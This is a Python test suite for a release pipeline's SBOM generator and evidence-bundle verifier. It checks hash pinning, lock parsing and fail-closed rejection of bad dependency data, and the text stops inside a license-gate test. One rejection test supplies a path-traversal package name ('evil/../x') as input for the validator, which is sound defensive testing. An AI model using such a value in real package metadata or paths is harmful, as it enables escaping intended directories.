#!/usr/bin/env python3
"""Release SBOM / evidence bundle / required-check gate: positive and fail-closed tests (Issue #100)."""
import contextlib
import hashlib
import importlib.util
import io
import json
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
COMMIT = "a" * 40
RENDERED = "kind: Pod\nspec:\n  containers:\n    - image: quay.io/x/app:1.2.3\n    - image: ghcr.io/y/z@sha256:" + "b" * 64 + "\n"


def ignored_contract_files():
    """copytree filter for what Git ignores under contracts/ (a copy has no ignore rules of its own)."""
    tree = bundle._load("test_contract_tree", "scripts/ci/contract_tree.py")
    kept = tree.files(ROOT)

    def junk(path):
        if ROOT / "contracts" not in path.parents or path.is_symlink():
            return False
        if path.is_dir():
            return tree.only_ignored(ROOT, path, kept)
        return path.relative_to(ROOT).as_posix() not in kept

    return lambda directory, names: {name for name in names if junk(Path(directory) / name)}


def github_filter_to_regex(pattern):
    """Approximate GitHub's tag filter matcher (documented "Filter pattern cheat sheet").

    A real pre-release tag push is the authoritative check.
    """
    out = []
    i = 0
    while i < len(pattern):
        c = pattern[i]
        if pattern.startswith("**", i):
            out.append(".*")
            i += 2
            continue
        if c == "*":
            out.append("[^/]*")
        elif c == "[":
            j = pattern.index("]", i)
            out.append(pattern[i:j + 1])
            i = j
        elif c in "+?" and out:
            out.append(c)
        else:
            out.append(re.escape(c))
        i += 1
    return re.compile("".join(out))


def load(name, rel):
    spec = importlib.util.spec_from_file_location(name, ROOT / rel)
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


sbom = load("t_sbom", "scripts/release/generate_sbom.py")
bundle = load("t_bundle", "scripts/release/evidence_bundle.py")
checks = load("t_checks", "scripts/release/verify_required_checks.py")
assets_gen = load("t_assets", "scripts/generate_platform_asset_inventory.py")
sizing_gen = load("t_sizing", "scripts/generate_sizing_report.py")
REAL_RENDER_SIZING = bundle.render_sizing  # un-patched: really renders both charts with helm
REAL_RENDER_CERTIFICATES = bundle.render_certificate_inventory  # un-patched


def _workload(name, replicas, cpu, mem):
    res = {"requests": {"cpu": cpu, "memory": mem}, "limits": {"cpu": cpu, "memory": mem}}
    return {"kind": "Deployment", "metadata": {"name": name, "namespace": "ns"},
            "spec": {"replicas": replicas, "template": {"spec": {"containers": [{"name": "c", "resources": res}]}}}}


def fake_render_sizing(root, report=None):
    """Helm-free stand-in for bundle.render_sizing: fixed synthetic workloads, profiles read from the checkout's env.sh/Vagrantfile."""
    if report is None:
        profiles = sizing_gen.parse_profiles((root / "scripts/common/env.sh").read_text(encoding="utf-8"),
                                             (root / "Vagrantfile").read_text(encoding="utf-8"))
        report = sizing_gen.build_report({"base": [_workload("a", 1, "100m", "256Mi")],
                                          "optional-services": [_workload("a", 1, "100m", "256Mi"), _workload("b", 2, "200m", "512Mi")]},
                                         profiles)
    return sizing_gen.serialize(report)


CERT_POLICIES = ("certificate-inventory.yaml", "asset-lifecycle.yaml")
_cert_render = []


def fake_render_certificate_inventory(root):
    """bundle.render_certificate_inventory with this checkout's chart render cached (tmp/gitops links to it);
    the declarations are read from `root` on every call."""
    mod = bundle._load("test_certificate_inventory", "scripts/ci/check-certificate-inventory.py")
    if not _cert_render:
        _cert_render.append(mod.render_profiles(ROOT))
    return mod.serialize(mod.build_report(_cert_render[0], root))


def asset_fixture():
    """Minimal synthetic inventory (no helm needed); same shape as generator.build_inventory()."""
    w = {"id": "Deployment/ns/app", "kind": "Deployment", "namespace": "ns", "chart": "beluga-platform",
         "replicas": "1", "images": ["quay.io/x/app:1.2.3"], "profiles": ["default"], "source": "beluga-platform/templates/a.yaml"}
    cr = {"id": "Kafka/ns/k", "kind": "Kafka", "apiVersion": "kafka.strimzi.io/v1", "namespace": "ns", "operator": "Strimzi",
          "profiles": ["default"], "source": "beluga-data/templates/k.yaml"}
    img = {"component": "Foo", "image": "quay.io/x/app:1.2.3", "version": "1.0", "license": "Apache-2.0",
           "consumers": ["Deployment/ns/app"], "profiles": ["default"],
           "lifecycle": {"support_status": "unknown", "eol_date": None, "eol_source": None,
                         "owner": "Component owner", "note": "synthetic fixture"}}
    st = {"name": "data", "type": "PVC", "namespace": "ns", "capacity": "1Gi", "consumer": "app",
          "profiles": ["default"], "source": "beluga-data/templates/p.yaml"}
    return {"scope": "declared-state static inventory; no live cluster connection",
            "charts": list(assets_gen.CHARTS), "profiles": list(assets_gen.PROFILES),
            "summary": {"workloads": 1, "customResources": 1, "images": 1, "storageAssets": 1,
                        "lifecycle": {"supported": 0, "eol": 0, "unknown": 1, "missing": 0}},
            "workloads": [w], "customResources": [cr], "images": [img], "storage": [st]}

VERSIONS = """| 컴포넌트 | 버전 | 이미지 | 라이선스 | 비고 |
|---|---|---|---|---|
| Foo | 1.0 | `quay.io/x/app:1.2.3` | Apache-2.0 | n |
| Bar | 2.0 | `ghcr.io/y/z:2.0@sha256:""" + "b" * 64 + """` | Apache-2.0 | base `images/bar/Dockerfile FROM python:3@sha256:""" + "c" * 64 + """` |
"""
MANAGER_LOCK = {"lockfileVersion": 3, "packages": {
    "": {"name": "beluga-manager", "workspaces": ["packages/*"]},
    "node_modules/@beluga-manager/web": {"resolved": "packages/web", "link": True},
    "node_modules/devtool": {"version": "9.0.0", "license": "GPL-3.0", "dev": True},
    "node_modules/left-pad": {"version": "1.3.0", "license": "MIT"},
    "node_modules/@scope/dual": {"version": "2.0.0", "license": "(MIT OR GPL-3.0)", "devOptional": True},
}}
MANAGER_POLICY = {"approvedLicenses": ["MIT", "Apache-2.0"], "exceptions": []}
POLICY = """approved_licenses: [Apache-2.0]
own_project_marker: {value: "해당 없음 — 자체 프로젝트", rationale: r}
license_classifications: {Apache-2.0: permissive}
"""


SAST_FIXTURES = ROOT / "tests/fixtures/release/sast"


def write_sast(directory, commit=COMMIT, **reports):
    """Copy the dry-run Trivy fixtures into `directory`, binding the identity to `commit`; `reports` replaces files."""
    directory.mkdir(parents=True, exist_ok=True)
    for src in SAST_FIXTURES.iterdir():
        shutil.copy(src, directory / src.name)
    identity = json.loads((directory / "sast-identity.json").read_text(encoding="utf-8"))
    identity.update(head_sha=commit, run_id=23456789012)
    (directory / "sast-identity.json").write_text(json.dumps(identity), encoding="utf-8")
    for name, content in reports.items():
        (directory / name).write_text(content if isinstance(content, str) else json.dumps(content), encoding="utf-8")


def trivy(results):
    """A config-scan report (sast.yml `scan-ref: rendered`)."""
    return {"SchemaVersion": 2, "ArtifactName": "rendered", "ArtifactType": "filesystem", "Results": results}


def trivy_secrets(results):
    """A secret-scan report (sast.yml `scan-ref: .`, a git checkout)."""
    return {"SchemaVersion": 2, "ArtifactName": ".", "ArtifactType": "repository", "Results": results}


class Fixture(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.versions = self.tmp / "VERSIONS.md"
        self.versions.write_text(VERSIONS, encoding="utf-8")
        (self.tmp / "policies").mkdir()
        self.policy = self.tmp / "policies/license-policy.yaml"
        self.policy.write_text(POLICY, encoding="utf-8")
        self.notice = self.tmp / "NOTICE"
        self.notice.write_text((ROOT / "NOTICE").read_text(encoding="utf-8"), encoding="utf-8")
        self.license = self.tmp / "LICENSE"
        self.license.write_text("license text\n", encoding="utf-8")
        self.committed_assets = self.tmp / "docs" / "platform-asset-inventory.md"
        self.committed_assets.parent.mkdir()
        self.committed_assets.write_text(assets_gen.render_markdown_en(asset_fixture()), encoding="utf-8")
        (self.tmp / "manager/policies").mkdir(parents=True)
        self.manager_lock = self.tmp / "manager/package-lock.json"
        self.manager_lock.write_text(json.dumps(MANAGER_LOCK), encoding="utf-8")
        self.manager_policy = self.tmp / "manager/policies/license-policy.json"
        self.manager_policy.write_text(json.dumps(MANAGER_POLICY), encoding="utf-8")
        (self.tmp / "scripts/common").mkdir(parents=True)
        shutil.copy(ROOT / "scripts/common/env.sh", self.tmp / "scripts/common/env.sh")
        shutil.copy(ROOT / "Vagrantfile", self.tmp / "Vagrantfile")
        # CLI subprocess tests are unpatched: the sizing report renders the charts of the checkout (here: self.tmp)
        (self.tmp / "gitops").symlink_to(ROOT / "gitops")
        # the sizing report really needs helm and the charts; unit tests use synthetic workloads (one test renders for real)
        patcher = mock.patch.object(bundle, "render_sizing", side_effect=fake_render_sizing)
        patcher.start()
        self.addCleanup(patcher.stop)
        for name in CERT_POLICIES:
            shutil.copy(ROOT / "policies" / name, self.tmp / "policies" / name)
        patcher = mock.patch.object(bundle, "render_certificate_inventory", side_effect=fake_render_certificate_inventory)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.out = self.tmp / "out"
        # #31: zero-finding Trivy reports of a sast.yml run on COMMIT (the committed dry-run fixtures, re-bound)
        self.sast = self.tmp / "sast"
        write_sast(self.sast)

    def build(self, rendered=RENDERED, version="v1.2.3", commit=COMMIT, build_identity=None):
        bundle.build(self.out, version, commit, self.versions, self.notice, self.policy, rendered, self.license,
                     asset_fixture(), build_identity=build_identity, sast_dir=self.sast)

    def verify(self, bundle_dir, expect_commit=None, allow_local_build=True):
        # self.tmp stands in for the checked-out release commit; the dependency locks are this repository's, like
        # build()'s default dependency_root (D-UPS-27)
        bundle.verify(bundle_dir, expect_commit, self.tmp, allow_local_build=allow_local_build, dependency_root=ROOT)


BOX_CATALOG = "https://dasomel.github.io/kube-ready-box/boxes/ubuntu-26.04-xfs.json"
BOX_URL = ("https://github.com/dasomel/kube-ready-box/releases/download/v0.3.6/"
           "ubuntu-26.04-xfs-vmware_desktop-arm64-0.3.6.box")
BOX_ENV = ('VAGRANT_PROVIDER="vmware_desktop"\nBOX_NAME="dasomel/ubuntu-26.04-xfs"\nBOX_VERSION="0.3.6"\n'
           'BOX_URL="' + BOX_CATALOG + '"\n')
SHA512_B64 = "A" * 86 + "=="  # 64 zero bytes
SHA512_HEX = "00" * 64
SHA512_FF_B64 = "/" * 85 + "w=="  # canonical base64 of 64 0xff bytes
NPM = "https://registry.npmjs.org/"
NPM_LOCK = {"lockfileVersion": 3, "packages": {
    "": {"name": "beluga-manager", "workspaces": ["packages/*"]},
    "node_modules/@beluga-manager/web": {"resolved": "packages/web", "link": True},
    "packages/web": {"name": "@beluga-manager/web", "version": "0.1.0"},
    "node_modules/@beluga-manager/core": {"version": "0.1.0", "resolved": NPM + "x.tgz",
                                          "integrity": "sha512-" + SHA512_B64},
    "node_modules/devtool": {"version": "9.0.0", "resolved": NPM + "devtool/-/devtool-9.0.0.tgz",
                             "integrity": "sha512-" + SHA512_B64, "dev": True},
    "node_modules/left-pad": {"version": "1.3.0", "resolved": NPM + "left-pad/-/left-pad-1.3.0.tgz",
                              "integrity": "sha512-" + SHA512_B64},
    "node_modules/@scope/dual": {"version": "2.0.0", "resolved": NPM + "@scope/dual/-/dual-2.0.0.tgz",
                                 "integrity": "sha512-" + SHA512_FF_B64, "devOptional": True},
    "node_modules/left-pad/node_modules/@scope/opt": {
        "version": "0.1.0", "resolved": NPM + "@scope/opt/-/opt-0.1.0.tgz",
        "integrity": "sha512-" + SHA512_B64, "optional": True},
}}


class SbomTests(Fixture):
    def dependency_fixture(self):
        root = self.tmp / "deps"
        (root / "configs").mkdir(parents=True)
        (root / "gitops/charts/beluga-data/files/pylock").mkdir(parents=True)
        (root / "images/flink").mkdir(parents=True)
        (root / "configs/upstream-artifacts.sha256").write_text(
            "a" * 64 + "  https://example.org/tool-v1.2.3.tar.gz\n"
            + "f" * 64 + "  " + BOX_URL + "\n", encoding="utf-8")
        (root / "configs/cluster.env").write_text(BOX_ENV, encoding="utf-8")
        pylock = root / "gitops/charts/beluga-data/files/pylock/runtime.txt"
        pylock.write_text(
            "Demo_Pkg[fast,extra]==2.0; python_version < '3.12' " + chr(92) + "\n"
            + "    --hash=sha256:" + "b" * 64 + " " + chr(92) + "\n"
            + "    --hash=sha256:" + "d" * 64 + " # via direct\n",
            encoding="utf-8",
        )
        (root / "requirements-ci.txt").write_text("tool==3.0 \\\n    --hash=sha256:" + "c" * 64 + "\n", encoding="utf-8")
        (root / "requirements-dbt-ci.txt").write_text("dbt-core==1.9.0 \\\n    --hash=sha256:" + "e" * 64 + "\n",
                                                      encoding="utf-8")
        (root / "manager").mkdir()
        (root / "manager/package-lock.json").write_text(json.dumps(NPM_LOCK), encoding="utf-8")
        lines = ["FROM flink:1", "RUN set -eu; \\"]
        for i in range(4):
            name = f"jar{i}-1.0.jar"
            lines.extend([f"  curl -fsSL -o /opt/flink/lib/{name} \\", f"    https://repo.example/{i}/1.0/{name}; \\"])
        lines.append("  printf '%s\\n' \\")
        for i in range(4):
            name = f"jar{i}-1.0.jar"
            lines.append(f"    '{i + 1:064x}  /opt/flink/lib/{name}' \\")
        lines.append("    | sha256sum -c -")
        (root / "images/flink/Dockerfile").write_text("\n".join(lines) + "\n", encoding="utf-8")
        return root, pylock

    def test_repository_dependency_sources_are_inventoried(self):
        root, _ = self.dependency_fixture()
        components = sbom.dependency_components(root)
        self.assertEqual(len(components), 12)  # 1 upstream + 1 runtime + 2 CI (ci + dbt) + 4 jars + 3 npm + 1 box
        scopes = [next(p["value"] for p in c["properties"] if p["name"] == "beluga:scope") for c in components]
        self.assertEqual(sorted(scopes), ["ci", "ci", "host-install"] + ["manager-runtime"] * 3 + ["release"] * 5
                         + ["runtime"])
        dbt = next(c for c in components if c["name"] == "dbt-core")
        self.assertEqual(dbt["properties"], [{"name": "beluga:scope", "value": "ci"},
                                             {"name": "beluga:source", "value": "requirements-dbt-ci.txt"}])
        self.assertFalse(any("research" in json.dumps(c) for c in components))
        pypi = next(c for c in components if c["name"] == "Demo_Pkg")
        self.assertEqual(pypi["purl"], "pkg:pypi/demo-pkg@2.0")
        props = {p["name"]: p["value"] for p in pypi["properties"]}
        self.assertEqual(props["beluga:scope"], "runtime")
        self.assertEqual(props["beluga:source"], "gitops/charts/beluga-data/files/pylock/runtime.txt")
        self.assertEqual(props["beluga:extras"], "extra,fast")
        self.assertEqual(props["beluga:marker"], "python_version < '3.12'")
        self.assertEqual(pypi["hashes"], [{"alg": "SHA-256", "content": "b" * 64}, {"alg": "SHA-256", "content": "d" * 64}])
        upstream = next(c for c in components if c["bom-ref"].startswith("upstream:"))
        self.assertEqual((upstream["name"], upstream["version"]), ("tool", "1.2.3"))
        self.assertEqual(upstream["externalReferences"], [{"type": "distribution", "url": "https://example.org/tool-v1.2.3.tar.gz"}])
        self.assertEqual(upstream["properties"][-1], {"name": "beluga:source", "value": sbom.UPSTREAM_LOCK})
        self.assertEqual(upstream["hashes"], [{"alg": "SHA-256", "content": "a" * 64}])
        self.assertTrue(all(c.get("hashes") for c in components))
        self.assertTrue(all(c["bom-ref"] for c in components))

    def test_vagrant_box_component_from_the_box_pin(self):
        root, _ = self.dependency_fixture()
        box = next(c for c in sbom.dependency_components(root) if c["bom-ref"].startswith("vagrant-box:"))
        self.assertEqual((box["name"], box["version"], box["scope"]), ("dasomel/ubuntu-26.04-xfs", "0.3.6", "required"))
        self.assertEqual(box["hashes"], [{"alg": "SHA-256", "content": "f" * 64}])
        self.assertEqual(box["externalReferences"], [{"type": "distribution", "url": BOX_URL}])
        props = {p["name"]: p["value"] for p in box["properties"]}
        self.assertEqual(props, {"beluga:scope": "host-install", "beluga:source": "configs/cluster.env",
                                 "beluga:vagrant-provider": "vmware_desktop", "beluga:architecture": "arm64",
                                 "beluga:vagrant-box-catalog": BOX_CATALOG})
        # the .box lock entry is not also emitted as a generic upstream file
        self.assertFalse(any(c["bom-ref"] == "upstream:" + BOX_URL for c in sbom.dependency_components(root)))

    def test_vagrant_box_unpinned_fails_closed(self):
        root, _ = self.dependency_fixture()
        env = root / "configs/cluster.env"
        lock = root / "configs/upstream-artifacts.sha256"
        for bad_env in (BOX_ENV.replace('BOX_VERSION="0.3.6"\n', ""), BOX_ENV.replace('"0.3.6"', '">= 0.3"'),
                        BOX_ENV.replace('"0.3.6"', '"0.3.7"'), BOX_ENV.replace("BOX_URL=", "# BOX_URL="),
                        BOX_ENV.replace('BOX_URL="https:', 'BOX_URL="http:')):
            with self.subTest(env=bad_env):
                env.write_text(bad_env, encoding="utf-8")
                with self.assertRaisesRegex(sbom.SbomError, "Vagrant box is not pinned"):
                    sbom.dependency_components(root)
        env.write_text(BOX_ENV, encoding="utf-8")
        lock.write_text("a" * 64 + "  https://example.org/tool-v1.2.3.tar.gz\n", encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "no SHA-256 pinned .box"):
            sbom.dependency_components(root)

    def test_real_vagrant_box_components(self):
        comps = sbom.vagrant_box_components(ROOT)
        self.assertEqual(sorted((c["name"], c["version"], c["scope"]) for c in comps),
                         [("dasomel/ubuntu-26.04-xfs", "0.3.7", "optional"), ("dasomel/ubuntu-26.04-xfs", "0.3.7", "required")])
        self.assertTrue(all(len(c["hashes"][0]["content"]) == 64 for c in comps))

    def npm(self, packages=None):
        lock = self.tmp / "npm-lock.json"
        lock.write_text(json.dumps({"lockfileVersion": 3, "packages": packages or NPM_LOCK["packages"]}), encoding="utf-8")
        return {c["bom-ref"]: c for c in sbom.npm_lock_components(lock)}

    def test_npm_production_components(self):
        comps = self.npm()
        # dev, link and @beluga-manager/* workspace entries are excluded; non-node_modules keys ignored
        self.assertEqual(sorted(comps), ["npm:node_modules/@scope/dual", "npm:node_modules/left-pad",
                                         "npm:node_modules/left-pad/node_modules/@scope/opt"])
        pad = comps["npm:node_modules/left-pad"]
        self.assertEqual(pad, {
            "type": "library", "bom-ref": "npm:node_modules/left-pad", "name": "left-pad", "version": "1.3.0",
            "scope": "required", "purl": "pkg:npm/left-pad@1.3.0",
            "hashes": [{"alg": "SHA-512", "content": SHA512_HEX}],
            "externalReferences": [{"type": "distribution", "url": NPM + "left-pad/-/left-pad-1.3.0.tgz"}],
            "properties": [{"name": "beluga:scope", "value": "manager-runtime"},
                           {"name": "beluga:source", "value": "manager/package-lock.json"}]})

    def test_npm_scoped_purl_base64_to_hex_and_optional_scope(self):
        comps = self.npm()
        dual = comps["npm:node_modules/@scope/dual"]
        self.assertEqual(dual["purl"], "pkg:npm/%40scope/dual@2.0.0")
        self.assertEqual(dual["hashes"], [{"alg": "SHA-512", "content": "ff" * 64}])
        self.assertEqual(dual["scope"], "optional")  # devOptional: selected (license gate) but optional
        nested = comps["npm:node_modules/left-pad/node_modules/@scope/opt"]
        self.assertEqual((nested["name"], nested["purl"]), ("@scope/opt", "pkg:npm/%40scope/opt@0.1.0"))
        self.assertEqual(nested["scope"], "optional")

    def test_npm_alias_uses_recorded_package_name(self):
        comps = self.npm({"node_modules/string-width-cjs": {
            "name": "string-width", "version": "4.2.3", "resolved": NPM + "string-width/-/string-width-4.2.3.tgz",
            "integrity": "sha512-" + SHA512_B64}})
        alias = comps["npm:node_modules/string-width-cjs"]
        self.assertEqual((alias["name"], alias["purl"]), ("string-width", "pkg:npm/string-width@4.2.3"))

    def test_npm_purl_lowercases_legacy_mixed_case_names(self):
        comps = self.npm({
            "node_modules/JSONStream": {"version": "1.3.5", "resolved": NPM + "JSONStream/-/JSONStream-1.3.5.tgz",
                                        "integrity": "sha512-" + SHA512_B64},
            "node_modules/@Scope/MixedCase": {"version": "1.0.0", "resolved": NPM + "@Scope/MixedCase/-/MixedCase-1.0.0.tgz",
                                              "integrity": "sha512-" + SHA512_B64}})
        legacy = comps["npm:node_modules/JSONStream"]
        self.assertEqual((legacy["name"], legacy["purl"]), ("JSONStream", "pkg:npm/jsonstream@1.3.5"))
        scoped = comps["npm:node_modules/@Scope/MixedCase"]
        self.assertEqual((scoped["name"], scoped["purl"]), ("@Scope/MixedCase", "pkg:npm/%40scope/mixedcase@1.0.0"))

    def test_npm_invalid_package_name_rejected(self):
        good = {"version": "1.0.0", "resolved": NPM + "a/-/a-1.0.0.tgz", "integrity": "sha512-" + SHA512_B64}
        for key, entry in (("node_modules/bad name", good), ("node_modules/a", dict(good, name="evil/../x")),
                           ("node_modules/a", dict(good, name=7))):
            with self.subTest(key=key, entry=entry), self.assertRaisesRegex(sbom.SbomError, "invalid package name"):
                self.npm({key: entry})

    def test_npm_non_canonical_sri_base64_rejected(self):
        # "/" * 86 + "==" decodes to the same 64 0xff bytes as SHA512_FF_B64 but has non-zero padding bits.
        self.assertEqual(sbom.base64.b64decode("/" * 86 + "=="), sbom.base64.b64decode(SHA512_FF_B64))
        entry = {"version": "1.0.0", "resolved": NPM + "a/-/a-1.0.0.tgz", "integrity": "sha512-" + "/" * 86 + "=="}
        with self.assertRaisesRegex(sbom.SbomError, "non-canonical sha512 integrity"):
            self.npm({"node_modules/a": entry})

    def test_npm_fail_closed(self):
        good = {"version": "1.0.0", "resolved": NPM + "a/-/a-1.0.0.tgz", "integrity": "sha512-" + SHA512_B64}
        cases = {
            "no integrity": {k: v for k, v in good.items() if k != "integrity"},
            "non-sha512 integrity": dict(good, integrity="sha1-" + "A" * 26 + "A="),
            "non-sha512 integrity ": dict(good, integrity="sha512-" + SHA512_B64 + " sha1-" + "A" * 27 + "="),
            "no version": {k: v for k, v in good.items() if k != "version"},
            "not resolved from": dict(good, resolved="https://registry.example.org/a/-/a-1.0.0.tgz"),
            "not resolved from ": dict(good, resolved="http://registry.npmjs.org/a/-/a-1.0.0.tgz"),
            "not resolved from  ": {k: v for k, v in good.items() if k != "resolved"},
        }
        for message, entry in cases.items():
            with self.subTest(message), self.assertRaisesRegex(sbom.SbomError, message.strip()):
                self.npm({"node_modules/a": entry})
        with self.assertRaisesRegex(sbom.SbomError, "no npm production dependencies"):
            self.npm({"node_modules/a": dict(good, dev=True)})

    def test_dependency_inventory_rejects_bad_npm_lock(self):
        root, _ = self.dependency_fixture()
        lock = json.loads((root / sbom.MANAGER_LOCK).read_text(encoding="utf-8"))
        del lock["packages"]["node_modules/left-pad"]["integrity"]
        (root / sbom.MANAGER_LOCK).write_text(json.dumps(lock), encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "no integrity"):
            sbom.dependency_components(root)

    def test_real_manager_lock_matches_third_party_licenses_selection(self):
        lock, policy = ROOT / tpl.MANAGER_LOCK, ROOT / tpl.MANAGER_POLICY
        comps = sbom.npm_lock_components(lock)
        # Keys, not names: robust to nested (a/node_modules/b) and aliased entries.
        self.assertEqual(sorted(c["bom-ref"] for c in comps),
                         sorted(f"npm:{key}" for key, _ in tpl.manager_production_entries(lock)))
        self.assertEqual(len(comps), len(tpl.manager_dependencies(lock, policy)))
        self.assertTrue(all(c["purl"].startswith("pkg:npm/") and len(c["hashes"][0]["content"]) == 128 for c in comps))
        # optional: the lock's `optional` entries (pg-cloudflare) plus the devOptional type-only packages
        # (@types/react, @types/react-dom, csstype), computed from the lock rather than hardcoded.
        expected_optional = sorted(f"npm:{key}" for key, data in tpl.manager_production_entries(lock)
                                   if data.get("optional") is True or data.get("devOptional") is True)
        self.assertEqual(sorted(c["bom-ref"] for c in comps if c["scope"] == "optional"), expected_optional)
        self.assertEqual(len(expected_optional), 4)

    def test_real_dependency_inventory_includes_dbt_ci_lock_not_research(self):
        sources = {p["value"] for c in sbom.dependency_components(ROOT) for p in c["properties"]
                   if p["name"] == "beluga:source"}
        self.assertIn("requirements-dbt-ci.txt", sources)
        self.assertIn("manager/package-lock.json", sources)
        self.assertNotIn("requirements-research.txt", sources)

    def test_real_upstream_lock_names_and_versions_are_exact(self):
        expected = {
            "argoproj/argo-cd/install.yaml": "3.6.4", "cert-manager": "1.21.3", "cnpg": "1.30.2",
            "cloudnative-pg/plugin-barman-cloud/manifest.yaml": "0.16.0", "strimzi-cluster-operator": "1.3.1",
            "apisix.apache.org_apisixroutes": "2.2.0", "apisix.apache.org_apisixupstreams": "2.2.0",
            "apisix.apache.org_apisixtlses": "2.2.0", "apisix.apache.org_apisixglobalrules": "2.2.0",
            "apisix.apache.org_apisixpluginconfigs": "2.2.0", "apisix.apache.org_apisixconsumers": "2.2.0",
            "apisix.apache.org_gatewayproxies": "2.2.0", "apisix.apache.org_backendtrafficpolicies": "2.2.0",
            "apisix.apache.org_httproutepolicies": "2.2.0", "apisix.apache.org_pluginconfigs": "2.2.0",
            "apisix.apache.org_consumers": "2.2.0", "apisix.apache.org_l4routepolicies": "2.2.0", "helm": "4.3.3", "k3s-io/k3s/install.sh": "1.36.7+k3s1",
            "k3s": "1.36.7+k3s1", "k3s-arm64": "1.36.7+k3s1", "cilium": "1.20.5",
            "metallb": "0.16.2", "flink-kubernetes-operator": "1.16.1"}
        actual = sbom.upstream_components(ROOT / sbom.UPSTREAM_LOCK)
        self.assertEqual(len(actual), 25)
        self.assertCountEqual([(c["name"], c["version"]) for c in actual], list(expected.items()) + [("helm", "4.3.3")])

    def test_dependency_inventory_rejects_malformed_upstream_lock(self):
        root, _ = self.dependency_fixture()
        lock = root / sbom.UPSTREAM_LOCK
        lock.write_text("not-a-hash https://example.org/tool-v1.2.3.tar.gz\n", encoding="utf-8")
        with self.assertRaises(sbom.SbomError):
            sbom.dependency_components(root)

    def test_dependency_inventory_rejects_malformed_requirement(self):
        root, pylock = self.dependency_fixture()
        pylock.write_text("Demo_Pkg==2.0\n", encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "missing SHA-256 hash"):
            sbom.dependency_components(root)
        pylock.write_text("this is malformed\n", encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "malformed hashed requirement"):
            sbom.dependency_components(root)

    def test_python_lock_rejects_dangling_continuation_and_duplicate_hash(self):
        root, pylock = self.dependency_fixture()
        digest = "b" * 64
        pylock.write_text("Demo==1.0 " + chr(92) + "\n\n", encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "dangling requirement continuation"):
            sbom.python_lock_components(pylock, "runtime.txt", "runtime")
        pylock.write_text("Demo==1.0 " + chr(92) + "\n    --hash=sha256:" + digest + " " + chr(92)
                          + "\n    --hash=sha256:" + digest + "\n", encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "duplicate SHA-256 hash"):
            sbom.python_lock_components(pylock, "runtime.txt", "runtime")

    def test_dependency_inventory_rejects_disagreeing_flink_jar_hashes(self):
        root, _ = self.dependency_fixture()
        dockerfile = root / sbom.FLINK_DOCKERFILE
        text = dockerfile.read_text(encoding="utf-8")
        text = text.replace("    | sha256sum -c -", "    '" + "f" * 64 + "  /opt/flink/lib/jar0-1.0.jar' \\\n    | sha256sum -c -")
        dockerfile.write_text(text, encoding="utf-8")
        with self.assertRaises(sbom.SbomError):
            sbom.dependency_components(root)

    def test_flink_duplicate_hash_and_url_output_hash_mismatch(self):
        root, _ = self.dependency_fixture()
        dockerfile = root / sbom.FLINK_DOCKERFILE
        original = dockerfile.read_text(encoding="utf-8")
        lines = original.splitlines()
        hash_lines = [i for i, line in enumerate(lines) if "  /opt/flink/lib/jar" in line and line.strip().startswith("'")]
        lines[hash_lines[1]] = lines[hash_lines[1]].replace("jar1-1.0.jar", "jar0-1.0.jar")
        dockerfile.write_text("\n".join(lines) + "\n", encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "duplicate Flink jar hash"):
            sbom.flink_jar_components(dockerfile)
        lines = original.splitlines()
        lines[hash_lines[0]] = lines[hash_lines[0]].replace("jar0-1.0.jar", "other.jar")
        dockerfile.write_text("\n".join(lines) + "\n", encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "URL/output/hash mismatch"):
            sbom.flink_jar_components(dockerfile)

    def test_components_from_versions_and_images(self):
        bom = sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, RENDERED)
        refs = {c["bom-ref"] for c in bom["components"]}
        self.assertIn("image:quay.io/x/app:1.2.3", refs)
        self.assertEqual(bom["specVersion"], "1.5")
        digest = [c for c in bom["components"] if c["name"] == "ghcr.io/y/z" and c["bom-ref"].startswith("image:")][0]
        self.assertEqual(digest["version"], "sha256:" + "b" * 64)

    def test_deterministic(self):
        a = sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, RENDERED)
        b = sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, RENDERED)
        self.assertEqual(a, b)

    def test_fail_closed_no_images(self):
        with self.assertRaises(sbom.SbomError):
            sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, "kind: ConfigMap\n")

    def test_fail_closed_untagged_image(self):
        with self.assertRaises(sbom.SbomError):
            sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, "image: quay.io/x/app\n")

    def test_fail_closed_empty_versions(self):
        self.versions.write_text("no table\n", encoding="utf-8")
        with self.assertRaises(sbom.SbomError):
            sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, RENDERED)

    def test_fail_closed_bad_commit(self):
        with self.assertRaises(sbom.SbomError):
            sbom.build_bom("v1.2.3", "short", self.versions, self.policy, RENDERED)


class BundleTests(Fixture):
    def test_roundtrip_and_cli_offline_verify(self):
        self.build()
        self.verify(self.out, COMMIT)
        # the CLI subprocess regenerates the sizing report with real helm, so ship the real one for it
        real_json, real_md = REAL_RENDER_SIZING(self.tmp)
        (self.out / bundle.SIZING_JSON).write_text(real_json, encoding="utf-8")
        (self.out / bundle.SIZING_MD).write_text(real_md, encoding="utf-8")
        (self.out / "SHA256SUMS").write_text(
            "\n".join(f"{bundle.sha256(self.out / n)}  {n}" for n in sorted(bundle.REQUIRED)) + "\n", encoding="utf-8")
        proc = subprocess.run([sys.executable, str(ROOT / "scripts/release/evidence_bundle.py"), "verify", str(self.out),
                               "--repo-root", str(self.tmp), "--allow-local-build", "--dependency-root", str(ROOT)],
                              capture_output=True, text=True)
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_unapproved_license_blocks_bundle(self):
        self.versions.write_text(VERSIONS.replace("Apache-2.0", "GPL-3.0"), encoding="utf-8")
